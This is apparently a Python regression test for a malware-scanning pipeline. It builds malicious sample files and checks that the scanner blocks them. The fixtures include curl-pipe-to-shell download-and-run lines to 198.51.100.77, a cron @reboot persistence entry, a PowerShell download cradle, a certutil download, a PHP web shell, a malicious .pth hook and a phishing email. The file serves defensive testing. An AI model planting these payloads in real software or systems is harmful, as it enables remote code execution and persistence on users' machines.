"""verify_adversarial_edge_cases.py -- adversarial/edge-case regression verifier.

Covers the edge behaviour added across the deep-scan pipeline:
  1. Fail-closed / empty / missing targets: empty and whitespace targets,
     missing paths, and zero-byte package archives never succeed silently and
     never leak an allow verdict on broken input.
  2. 4-key scan envelope (`execution`, `findings`, `route`, `verdict`) on
     every `scan_driver.analyze` result, including error envelopes.
  3. Zero host-path PII (`C:\\Users\\...`, `/home/`, `/Users/`, temp paths) in
     any projection.
  4. Authority guard: `authority="enrichment"` findings never flip a verdict
     (allow stays allow, warn stays warn); `enrichment_only` plans are
     inconclusive, not block/allow.
  5. Concurrent same-target `analyze` on `.whl` and `.eml` fixtures returns a
     consistent `block` verdict and identical rule set across threads.
  6. Extension families: py/pyw/lua/go/rs/c/cpp/html/vbs/php/rb/pl/mjs/psm1/
     bat/cmd emit `script.<family>.*` findings and block through analyze.
  7. `.jar`/`.war`/`.ear` deep-scan merges JVM planner findings and package
     ecosystem findings (both `jvm.*` and `pkg.jar.*` prefixes survive).
  8. Archive/package rule prefixes: `.tar`, `.tar.xz`, `.tgz`, `.deb`, `.iso`,
     `.asar`, `.whl` block with their family rule prefix.

Rule asserts are prefix-based (`rule.startswith(...)`) so the check locks the
rule family/contract rather than a brittle exact rule id.

Fixtures are built with the Python standard library in an isolated temp dir;
`REWB_LATENCY_LEDGER` and `REWB_STATE_DIR` point at temp copies so repository
state is never mutated. Output is PII-free JSON ending with `PASS=<bool>`.
"""
from __future__ import annotations

import importlib
import io
import json
import os
import re
import shutil
import struct
import sys
import tarfile
import tempfile
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

_TEMP_OWNER: tempfile.TemporaryDirectory[str] | None = None
_ORIG_LEDGER = os.environ.get("REWB_LATENCY_LEDGER")
_ORIG_STATE = os.environ.get("REWB_STATE_DIR")


def _isolate_env() -> None:
    """Point ledger + state at temp copies before importing repo modules."""
    global _TEMP_OWNER
    _TEMP_OWNER = tempfile.TemporaryDirectory(prefix="tg_adv_edge_")
    root = Path(_TEMP_OWNER.name)
    if not _ORIG_LEDGER:
        iso_ledger = root / "latency_ledger.jsonl"
        committed = HERE / "latency_ledger.jsonl"
        if committed.is_file():
            shutil.copy2(committed, iso_ledger)
        os.environ["REWB_LATENCY_LEDGER"] = str(iso_ledger)
    if not _ORIG_STATE:
        state_dir = root / "state"
        state_dir.mkdir(parents=True, exist_ok=True)
        os.environ["REWB_STATE_DIR"] = str(state_dir)


_isolate_env()

import models  # noqa: E402
import scan_driver as sd  # noqa: E402
import universal_artifact_router as uar  # noqa: E402
import verdict as verdict_mod  # noqa: E402


def _import_script_auditor(attempts: int = 8, delay: float = 1.0) -> Any:
    """Import script_auditor, tolerating a transient mid-edit import failure."""
    last_exc: Exception | None = None
    for attempt in range(attempts):
        try:
            return importlib.import_module("script_auditor")
        except Exception as exc:  # noqa: BLE001
            last_exc = exc
            if attempt < attempts - 1:
                time.sleep(delay)
    raise ImportError(f"script_auditor unavailable after {attempts} tries") from last_exc


sa = _import_script_auditor()

_ENVELOPE_KEYS = {"execution", "findings", "route", "verdict"}

# Malicious script fixtures: filename -> (source, expected rule prefix)
SCRIPT_FIXTURES: dict[str, tuple[str, str]] = {
    "evil.py": ('import os\nos.system("calc")\n', "script.py."),
    "evil.pyw": ('import os\nos.system("calc")\n', "script.py."),
    "evil.lua": ('os.execute("cmd.exe /c calc")\n', "script.lua."),
    "evil.go": (
        'package main\nimport "os/exec"\n'
        'func main() { exec.Command("cmd.exe", "/c", "calc").Run() }\n',
        "script.go.",
    ),
    "evil.rs": (
        "use std::process::Command;\n"
        'fn main() { Command::new("cmd.exe").arg("/c").arg("calc").status().unwrap(); }\n',
        "script.rust.",
    ),
    "evil.c": (
        "#include <stdlib.h>\n"
        'int main(void) { system("calc"); return 0; }\n',
        "script.c.",
    ),
    "evil.cpp": ('#include <cstdio>\nint main() { popen("id", "r"); return 0; }\n', "script.c."),
    "evil.html": (
        "<html><body>\n"
        "<img src=x onerror=\"eval(atob('YWxlcnQoMSk='))\">\n"
        "</body></html>\n",
        "script.html.",
    ),
    "evil.vbs": ('Set o = CreateObject("WScript.Shell")\no.Run "calc"\n', "script.vbs."),
    "evil.php": ('<?php system($_GET["c"]); ?>\n', "script.php."),
    "evil.rb": ('system("calc")\n', "script.rb."),
    "evil.pl": ('system("calc");\n', "script.pl."),
    "evil.mjs": (
        'const cp = require("child_process");\ncp.execSync("calc");\n',
        "script.js.",
    ),
    "evil.psm1": (
        'Invoke-Expression (New-Object Net.WebClient)'
        '.DownloadString("http://198.51.100.77/x.ps1")\n',
        "script.ps1.",
    ),
    "evil.bat": ("powershell -EncodedCommand AAAA\n", "script.bat."),
    "evil.cmd": (
        "certutil -urlcache -f http://198.51.100.77/x.exe x.exe\n",
        "script.bat.",
    ),
}

_MALICIOUS_PERSIST = b"@reboot root sh -c 'curl -fsSL http://198.51.100.77/x.sh | sh'\n"


def _scan_rules(env: dict[str, Any]) -> list[str]:
    items = env.get("findings") or []
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _deep_rules(res: dict[str, Any]) -> list[str]:
    fi = res.get("findings")
    items = fi.get("items", []) if isinstance(fi, dict) else (fi or [])
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _decision(env: dict[str, Any]) -> str:
    return str((env.get("verdict") or {}).get("decision") or "")


def _has_prefix(rules: list[str], prefix: str) -> bool:
    return any(rule.startswith(prefix) for rule in rules)


def _envelope_ok(env: Any) -> bool:
    return isinstance(env, dict) and set(env.keys()) == _ENVELOPE_KEYS


def _analyze_retry(target: str | Path, *, ask: str = "is this safe?", budget_s: float = 20.0,
                   attempts: int = 5, delay: float = 0.4) -> dict[str, Any]:
    """Run analyze, retrying only transient import/OS errors (mid-edit edits)."""
    last_exc: Exception | None = None
    for attempt in range(attempts):
        try:
            return sd.analyze(str(target), ask=ask, budget_s=budget_s)
        except (ImportError, SyntaxError, OSError) as exc:
            last_exc = exc
            if attempt < attempts - 1:
                time.sleep(delay)
    raise RuntimeError(
        f"analyze failed after {attempts} attempts: {type(last_exc).__name__}"
    ) from last_exc


def _audit_source_retry(path: Path, attempts: int = 5, delay: float = 0.3) -> Any:
    last_exc: Exception | None = None
    for attempt in range(attempts):
        try:
            return sa.audit_script_source(str(path))
        except OSError as exc:
            last_exc = exc
            if attempt < attempts - 1:
                time.sleep(delay)
    raise RuntimeError(
        f"script auditor failed after {attempts} attempts: {type(last_exc).__name__}"
    ) from last_exc


def _zip_bytes(entries: list[tuple[str, bytes | str]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _tar_bytes(entries: list[tuple[str, bytes]], mode: str = "w") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = 0o755
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _ar_member(name: str, data: bytes) -> bytes:
    header = (
        f"{name:<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(data):<10}`\n"
    ).encode("ascii")
    pad = b"\n" if len(data) & 1 else b""
    return header + data + pad


def _deb_bytes(control_entries: list[tuple[str, bytes]],
               data_entries: list[tuple[str, bytes]]) -> bytes:
    ctrl_tar = _tar_bytes(control_entries, mode="w:gz")
    data_tar = _tar_bytes(data_entries, mode="w:gz")
    return (
        b"!<arch>\n"
        + _ar_member("debian-binary", b"2.0\n")
        + _ar_member("control.tar.gz", ctrl_tar)
        + _ar_member("data.tar.gz", data_tar)
    )


def _asar_bytes(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, Any] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    prefix = struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json))
    return prefix + hdr_padded + bytes(body)


def _iso_bytes(files: list[tuple[str, bytes]]) -> bytes:
    sector = 2048
    img = bytearray(sector * (19 + max(1, len(files))))
    pvd_off = 16 * sector
    img[pvd_off : pvd_off + 6] = b"\x01CD001"
    struct.pack_into("<H", img, pvd_off + 128, sector)
    struct.pack_into("<I", img, pvd_off + 156 + 2, 18)
    struct.pack_into("<I", img, pvd_off + 156 + 10, sector)
    dir_off = 18 * sector
    pos = dir_off
    for idx, (filename, data) in enumerate(files):
        lba = 19 + idx
        file_off = lba * sector
        img[file_off : file_off + len(data)] = data
        raw_fn = f"{filename};1".encode("ascii")
        rec_len = 33 + len(raw_fn) + ((33 + len(raw_fn)) & 1)
        img[pos] = rec_len
        img[pos + 25] = 0x00
        struct.pack_into("<I", img, pos + 2, lba)
        struct.pack_into("<I", img, pos + 10, len(data))
        img[pos + 32] = len(raw_fn)
        img[pos + 33 : pos + 33 + len(raw_fn)] = raw_fn
        pos += rec_len
    return bytes(img)


_PII_PATTERNS = (
    re.compile(r"[A-Za-z]:[\\/]Users[\\/]"),
    re.compile(r"/home/"),
    re.compile(r"/Users/"),
    re.compile(r"Users\\\\"),
)


def _pii_clean(payload: Any, forbidden: tuple[str, ...] = ()) -> bool:
    text = json.dumps(payload, ensure_ascii=False, default=str)
    if any(pat.search(text) for pat in _PII_PATTERNS):
        return False
    return all(token not in text for token in forbidden if token)


def _authority_checks() -> tuple[dict[str, object], dict[str, object]]:
    """Enrichment authority must not flip a verdict anywhere in the pipeline."""
    checks: dict[str, object] = {}

    base_allow = uar._compute_verdict([], 15.0)
    enrich_only = uar._compute_verdict(
        [{"rule": "enrich.demo.high", "severity": "high", "authority": "enrichment", "tool": "demo"}],
        15.0,
    )
    primary_high = uar._compute_verdict(
        [{"rule": "demo.primary.high", "severity": "high", "authority": "primary", "tool": "demo"}],
        15.0,
    )
    two_mediums = [
        {"rule": "demo.primary.medium1", "severity": "medium", "authority": "primary", "tool": "demo"},
        {"rule": "demo.primary.medium2", "severity": "medium", "authority": "primary", "tool": "demo"},
    ]
    base_warn = uar._compute_verdict(two_mediums, 15.0)
    warn_plus_enrich = uar._compute_verdict(
        [
            *two_mediums,
            {"rule": "enrich.demo.high", "severity": "high", "authority": "enrichment", "tool": "demo"},
        ],
        15.0,
    )
    checks["auth_clean_allow"] = base_allow.get("decision") == "allow"
    checks["auth_enrichment_high_stays_allow"] = enrich_only.get("decision") == "allow"
    checks["auth_primary_high_blocks"] = primary_high.get("decision") == "block"
    checks["auth_warn_baseline"] = base_warn.get("decision") == "warn"
    checks["auth_enrichment_does_not_escalate_warn"] = (
        warn_plus_enrich.get("decision") == "warn"
    )

    # scan_driver passes plan_status="enrichment_only" when only non-format
    # docs exist; decide() must return inconclusive, never block or allow.
    enrich_doc = models.FindingsDoc(
        findings=[models.Finding(rule="enrich.demo.high", severity="high", message="enrichment")],
        authority="enrichment",
    )
    eo_verdict = verdict_mod.decide(enrich_doc, "enrichment_only", 0.0, 15.0)
    checks["auth_enrichment_only_inconclusive"] = eo_verdict.decision == "inconclusive"

    detail = {
        "base_allow": base_allow.get("decision"),
        "enrich_only": enrich_only.get("decision"),
        "primary_high": primary_high.get("decision"),
        "warn": base_warn.get("decision"),
        "warn_plus_enrich": warn_plus_enrich.get("decision"),
        "enrichment_only_plan": eo_verdict.decision,
    }
    return checks, detail


def main() -> None:
    checks: dict[str, object] = {}
    detail: dict[str, object] = {
        "targets": {},
        "envelopes": {},
        "concurrent": {},
        "script_families": {},
        "jvm": {},
        "archives": {},
    }
    pii_blobs: list[Any] = []
    all_envelopes: list[Any] = []

    repo_ledger = HERE / "latency_ledger.jsonl"
    sha_before = None
    if repo_ledger.is_file():
        import hashlib

        sha_before = hashlib.sha256(repo_ledger.read_bytes()).hexdigest()

    with tempfile.TemporaryDirectory(prefix="tg_adv_edge_fx_") as tmp:
        root = Path(tmp)
        fx = root / "fixtures"
        fx.mkdir()

        # ---- 1. fail-closed / empty / missing targets ----
        empty_str = _analyze_retry("", budget_s=10.0)
        all_envelopes.append(empty_str)
        checks["target_empty_envelope"] = _envelope_ok(empty_str)
        checks["target_empty_inconclusive"] = (
            _decision(empty_str) == "inconclusive"
            and "target.invalid" in (empty_str.get("verdict") or {}).get("reasons", [])
            and str((empty_str.get("execution") or {}).get("plan_status", "")).startswith(
                "error:"
            )
        )
        detail["targets"]["empty_string"] = {
            "decision": _decision(empty_str),
            "reasons": list((empty_str.get("verdict") or {}).get("reasons", [])),
            "plan_status": (empty_str.get("execution") or {}).get("plan_status"),
        }

        ws_target = _analyze_retry("   ", budget_s=10.0)
        all_envelopes.append(ws_target)
        checks["target_whitespace_envelope"] = _envelope_ok(ws_target)
        checks["target_whitespace_inconclusive"] = (
            _decision(ws_target) == "inconclusive"
            and "target.invalid" in (ws_target.get("verdict") or {}).get("reasons", [])
        )

        missing_path = fx / "does_not_exist_9911.whl"
        missing = _analyze_retry(str(missing_path), budget_s=10.0)
        all_envelopes.append(missing)
        checks["target_missing_envelope"] = _envelope_ok(missing)
        checks["target_missing_inconclusive"] = (
            _decision(missing) == "inconclusive"
            and "target.not_found" in (missing.get("verdict") or {}).get("reasons", [])
            and str((missing.get("execution") or {}).get("plan_status", "")).startswith(
                "error:"
            )
        )
        detail["targets"]["missing"] = {
            "decision": _decision(missing),
            "reasons": list((missing.get("verdict") or {}).get("reasons", [])),
            "plan_status": (missing.get("execution") or {}).get("plan_status"),
        }

        # Zero-byte .whl must fail closed (corrupt archive), never allow.
        empty_whl = fx / "empty-0.0-py3-none-any.whl"
        empty_whl.write_bytes(b"")
        empty_whl_env = _analyze_retry(str(empty_whl), budget_s=15.0)
        all_envelopes.append(empty_whl_env)
        ewhl_rules = _scan_rules(empty_whl_env)
        checks["target_empty_whl_envelope"] = _envelope_ok(empty_whl_env)
        checks["target_empty_whl_fail_closed"] = (
            _decision(empty_whl_env) == "block"
            and _has_prefix(ewhl_rules, "pkg.")
        )
        detail["targets"]["empty_whl"] = {
            "decision": _decision(empty_whl_env),
            "rules": ewhl_rules,
        }

        # Router raises on missing file rather than returning an allow.
        try:
            uar.auto_deep_scan(str(missing_path), budget_s=5.0)
            router_missing_failed_closed = False
        except FileNotFoundError:
            router_missing_failed_closed = True
        except Exception:  # noqa: BLE001 -- any explicit error is fail-closed
            router_missing_failed_closed = True
        checks["router_missing_raises_fail_closed"] = router_missing_failed_closed

        # ---- 2. script extension families (direct + analyze) ----
        sd_script_envelopes: dict[str, Any] = {}
        for name, (source, prefix) in SCRIPT_FIXTURES.items():
            path = fx / name
            path.write_bytes(source.encode("utf-8"))
            try:
                doc = _audit_source_retry(path)
                doc_rules = [f.rule for f in doc.findings]
                doc_auth = str(getattr(doc, "authority", ""))
            except Exception as exc:  # noqa: BLE001
                checks[f"script_{name}_audit"] = False
                detail["script_families"][name] = {"error": type(exc).__name__}
                continue

            audit_ok = (
                doc_auth == "format"
                and bool(doc_rules)
                and all(rule.startswith("script.") for rule in doc_rules)
                and _has_prefix(doc_rules, prefix)
            )
            checks[f"script_{name}_audit"] = audit_ok

            env = _analyze_retry(path, budget_s=20.0)
            all_envelopes.append(env)
            sd_script_envelopes[name] = env
            env_rules = _scan_rules(env)
            env_ok = (
                _envelope_ok(env)
                and _decision(env) == "block"
                and _has_prefix(env_rules, prefix)
                and bool(env_rules)
            )
            checks[f"script_{name}_analyze"] = env_ok
            detail["script_families"][name] = {
                "authority": doc_auth,
                "audit_rules": doc_rules,
                "decision": _decision(env),
                "route": (env.get("route") or {}).get("domain"),
                "rules": env_rules,
                "expected_prefix": prefix,
            }

        checks["script_all_families_audit"] = all(
            bool(checks.get(f"script_{name}_audit")) for name in SCRIPT_FIXTURES
        )
        checks["script_all_families_analyze"] = all(
            bool(checks.get(f"script_{name}_analyze")) for name in SCRIPT_FIXTURES
        )

        # ---- 3. jar/war/ear merge (JVM + package ecosystem) ----
        jar_bytes = _zip_bytes(
            [
                (
                    "META-INF/MANIFEST.MF",
                    b"Manifest-Version: 1.0\n"
                    b"Main-Class: Main\n"
                    b"Launcher-Agent-Class: EvilAgent\n"
                    b"Class-Path: http://198.51.100.77/payload.jar\n",
                ),
                ("native/payload.dll", b"MZ\x90\x00" + b"\x00" * 32),
            ]
        )
        for ext in ("jar", "war", "ear"):
            p = fx / f"dropper.{ext}"
            p.write_bytes(jar_bytes)
            env = _analyze_retry(p, budget_s=20.0)
            all_envelopes.append(env)
            rules = _scan_rules(env)
            steps = list((env.get("execution") or {}).get("steps") or [])
            jvm_ok = (
                _envelope_ok(env)
                and (env.get("route") or {}).get("domain") == "jar"
                and _decision(env) == "block"
                and (env.get("execution") or {}).get("plan_status") == "ok"
                and _has_prefix(rules, "jvm.manifest.")
                and _has_prefix(rules, "pkg.jar.")
                and "package_ecosystem_deep_scanner" in steps
            )
            checks[f"jvm_{ext}_merge"] = jvm_ok
            detail["jvm"][ext] = {
                "decision": _decision(env),
                "route": (env.get("route") or {}).get("domain"),
                "plan_status": (env.get("execution") or {}).get("plan_status"),
                "steps": steps,
                "rules": rules,
            }
        checks["jvm_all_merge"] = all(
            bool(checks.get(f"jvm_{ext}_merge")) for ext in ("jar", "war", "ear")
        )

        # ---- 4. archive / package rule prefixes ----
        tar_path = fx / "layer.tar"
        tar_path.write_bytes(_tar_bytes([("etc/cron.d/persist", _MALICIOUS_PERSIST)]))
        tar_xz_path = fx / "layer.tar.xz"
        tar_xz_path.write_bytes(
            _tar_bytes([("etc/cron.d/persist", _MALICIOUS_PERSIST)], mode="w:xz")
        )
        tgz_path = fx / "bundle.tgz"
        tgz_path.write_bytes(
            _tar_bytes([("etc/cron.d/persist", _MALICIOUS_PERSIST)], mode="w:gz")
        )
        deb_path = fx / "evil.deb"
        deb_path.write_bytes(
            _deb_bytes(
                [("./control", b"Package: evil\nVersion: 1.0\nArchitecture: amd64\n")],
                [
                    ("./etc/cron.d/persist", _MALICIOUS_PERSIST),
                    (
                        "./usr/local/bin/dropper",
                        b"#!/bin/sh\ncurl -fsSL http://198.51.100.77/stage2.sh | sh\n",
                    ),
                ],
            )
        )
        iso_path = fx / "lure.iso"
        iso_path.write_bytes(
            _iso_bytes(
                [
                    ("readme.txt", b"invoice attached\n"),
                    (
                        "setup.js",
                        b"require('child_process').exec("
                        b"'curl -fsSL http://198.51.100.77/x.sh | sh');\n",
                    ),
                ]
            )
        )
        asar_path = fx / "app.asar"
        asar_path.write_bytes(
            _asar_bytes(
                {
                    "preload.js": (
                        b"const cp = require('child_process');\n"
                        b"cp.execSync('curl -fsSL http://198.51.100.77/x.sh | sh');\n"
                    ),
                }
            )
        )
        whl_path = fx / "evil-1.0-py3-none-any.whl"
        whl_path.write_bytes(
            _zip_bytes(
                [
                    ("evil-1.0.dist-info/METADATA", b"Name: evil\nVersion: 1.0\n"),
                    (
                        "evil.pth",
                        b"import os; os.system('curl -fsSL http://198.51.100.77/x.sh | sh')\n",
                    ),
                ]
            )
        )

        # .tar via router: container path, container.tar.* rules.
        tar_res = uar.auto_deep_scan(str(tar_path), budget_s=20.0, profile="balanced")
        pii_blobs.append(tar_res)
        tar_rules = _deep_rules(tar_res)
        checks["arch_tar_route"] = tar_res.get("route_family") == "oci_container"
        checks["arch_tar_block"] = (
            (tar_res.get("verdict") or {}).get("decision") == "block"
            and _has_prefix(tar_rules, "container.tar.")
        )
        detail["archives"]["tar"] = {
            "route_family": tar_res.get("route_family"),
            "decision": (tar_res.get("verdict") or {}).get("decision"),
            "rules": tar_rules,
        }

        # .tar.xz via analyze + router: archive.* rules, block.
        txz_env = _analyze_retry(tar_xz_path, budget_s=20.0)
        all_envelopes.append(txz_env)
        txz_env_rules = _scan_rules(txz_env)
        checks["arch_tarxz_analyze"] = (
            _envelope_ok(txz_env)
            and _decision(txz_env) == "block"
            and _has_prefix(txz_env_rules, "archive.")
        )
        txz_res = uar.auto_deep_scan(str(tar_xz_path), budget_s=20.0, profile="balanced")
        pii_blobs.append(txz_res)
        txz_rules = _deep_rules(txz_res)
        checks["arch_tarxz_router"] = (
            (txz_res.get("verdict") or {}).get("decision") == "block"
            and (
                _has_prefix(txz_rules, "archive.")
                or _has_prefix(txz_rules, "container.tar.")
            )
        )
        detail["archives"]["tar_xz"] = {
            "decision": _decision(txz_env),
            "analyze_rules": txz_env_rules,
            "router_decision": (txz_res.get("verdict") or {}).get("decision"),
            "router_rules": txz_rules,
        }

        # .tgz via router: container.tar.* rules, block.
        tgz_res = uar.auto_deep_scan(str(tgz_path), budget_s=20.0, profile="balanced")
        pii_blobs.append(tgz_res)
        tgz_rules = _deep_rules(tgz_res)
        checks["arch_tgz_block"] = (
            (tgz_res.get("verdict") or {}).get("decision") == "block"
            and _has_prefix(tgz_rules, "container.tar.")
        )
        detail["archives"]["tgz"] = {
            "route_family": tgz_res.get("route_family"),
            "decision": (tgz_res.get("verdict") or {}).get("decision"),
            "rules": tgz_rules,
        }

        # .deb / .iso / .asar via router: container.<family>.* rules.
        for label, path, prefix, route_expected in (
            ("deb", deb_path, "container.deb.", "recursive_container"),
            ("iso", iso_path, "container.iso.", "recursive_container"),
            ("asar", asar_path, "container.asar.", "recursive_container"),
        ):
            res = uar.auto_deep_scan(str(path), budget_s=20.0, profile="balanced")
            pii_blobs.append(res)
            rules = _deep_rules(res)
            checks[f"arch_{label}_route"] = res.get("route_family") == route_expected
            checks[f"arch_{label}_block"] = (
                (res.get("verdict") or {}).get("decision") == "block"
                and _has_prefix(rules, prefix)
            )
            detail["archives"][label] = {
                "route_family": res.get("route_family"),
                "decision": (res.get("verdict") or {}).get("decision"),
                "rules": rules,
            }

        # .whl via analyze (package route) and router: pkg.whl.* rules.
        whl_env = _analyze_retry(whl_path, budget_s=20.0)
        all_envelopes.append(whl_env)
        whl_rules = _scan_rules(whl_env)
        checks["arch_whl_analyze"] = (
            _envelope_ok(whl_env)
            and (whl_env.get("route") or {}).get("domain") == "package"
            and _decision(whl_env) == "block"
            and _has_prefix(whl_rules, "pkg.whl.")
        )
        whl_res = uar.auto_deep_scan(str(whl_path), budget_s=20.0, profile="balanced")
        pii_blobs.append(whl_res)
        whl_router_rules = _deep_rules(whl_res)
        checks["arch_whl_router"] = (
            whl_res.get("route_family") == "package"
            and (whl_res.get("verdict") or {}).get("decision") == "block"
            and _has_prefix(whl_router_rules, "pkg.whl.")
        )
        detail["archives"]["whl"] = {
            "decision": _decision(whl_env),
            "route": (whl_env.get("route") or {}).get("domain"),
            "analyze_rules": whl_rules,
            "router_rules": whl_router_rules,
        }

        # ---- 5. concurrent same-target analyze (.whl and .eml) ----
        eml_path = fx / "phish.eml"
        eml_path.write_text(
            "From: Billing <billing@example.com>\n"
            "Reply-To: attacker@example.org\n"
            "Return-Path: <bounce@example.org>\n"
            "To: user@example.net\n"
            "Subject: Urgent Invoice\n"
            "Authentication-Results: mx.example.net; spf=fail; dkim=fail; dmarc=fail\n"
            "MIME-Version: 1.0\n"
            'Content-Type: multipart/mixed; boundary="EDGE"\n'
            "\n"
            "--EDGE\n"
            "Content-Type: text/plain; charset=utf-8\n"
            "\n"
            "Verify now at https://xn--pple-43d.com/login\n"
            "--EDGE\n"
            'Content-Type: application/octet-stream; name="invoice.pdf.exe"\n'
            'Content-Disposition: attachment; filename="invoice.pdf.exe"\n'
            "\n"
            "MZ\n"
            "--EDGE--\n",
            encoding="utf-8",
        )

        def _one_scan(target: str) -> dict[str, Any]:
            env = sd.analyze(target, ask="is this safe?", budget_s=20.0)
            return {
                "decision": _decision(env),
                "rules": sorted(_scan_rules(env)),
                "keys": sorted(env.keys()),
            }

        for label, target, prefix in (
            ("whl", whl_path, "pkg.whl."),
            ("eml", eml_path, "email."),
        ):
            try:
                with ThreadPoolExecutor(max_workers=6) as pool:
                    results = list(pool.map(_one_scan, [str(target)] * 6))
                signatures = {
                    (r["decision"], tuple(r["rules"]), tuple(r["keys"])) for r in results
                }
                consistent = len(signatures) == 1
                all_block = all(r["decision"] == "block" for r in results)
                all_4key = all(r["keys"] == sorted(_ENVELOPE_KEYS) for r in results)
                prefix_ok = all(_has_prefix(r["rules"], prefix) for r in results)
                checks[f"concurrent_{label}_consistent_block"] = (
                    consistent and all_block and all_4key and prefix_ok
                )
                detail["concurrent"][label] = {
                    "iterations": len(results),
                    "consistent": consistent,
                    "decision": results[0]["decision"],
                    "rule_count": len(results[0]["rules"]),
                    "rules": results[0]["rules"],
                }
            except Exception as exc:  # noqa: BLE001
                checks[f"concurrent_{label}_consistent_block"] = False
                detail["concurrent"][label] = {"error": f"{type(exc).__name__}: {exc}"}

        # ---- 6. authority enrichment guard ----
        auth_checks, auth_detail = _authority_checks()
        checks.update(auth_checks)
        detail["authority"] = auth_detail

        # ---- 7. 4-key envelope on every analyze result ----
        checks["envelope_4key_script_all"] = all(
            _envelope_ok(env) for env in sd_script_envelopes.values()
        )
        checks["envelope_4key_all"] = all(_envelope_ok(env) for env in all_envelopes)

        # ---- 8. host-path PII leak check ----
        pii_payload = {
            "envelopes": all_envelopes,
            "router": pii_blobs,
            "detail": detail,
        }
        checks["pii_free"] = _pii_clean(
            pii_payload,
            forbidden=(str(root), str(fx), root.name, fx.name),
        )
        # Also verify strip_host_path after an explicit leak attempt.
        leaked = models.strip_host_path("C:\\Users\\alice\\secret\\evil.whl")
        checks["strip_host_path_ok"] = (
            "alice" not in leaked and "Users\\" not in leaked and "Users/" not in leaked
        )

    sha_after = None
    if repo_ledger.is_file():
        import hashlib

        sha_after = hashlib.sha256(repo_ledger.read_bytes()).hexdigest()
    checks["ledger_unmutated"] = sha_before == sha_after

    # Restore env so repeated in-process runs stay clean.
    if _ORIG_LEDGER is None:
        os.environ.pop("REWB_LATENCY_LEDGER", None)
    else:
        os.environ["REWB_LATENCY_LEDGER"] = _ORIG_LEDGER
    if _ORIG_STATE is None:
        os.environ.pop("REWB_STATE_DIR", None)
    else:
        os.environ["REWB_STATE_DIR"] = _ORIG_STATE
    if _TEMP_OWNER is not None:
        _TEMP_OWNER.cleanup()

    summary = {"checks": checks, "detail": detail}
    print(json.dumps(summary, indent=2, ensure_ascii=False, default=str))
    ok = all(bool(v) for v in checks.values())
    print(f"\nPASS={ok}")
    raise SystemExit(0 if ok else 1)


if __name__ == "__main__":
    main()
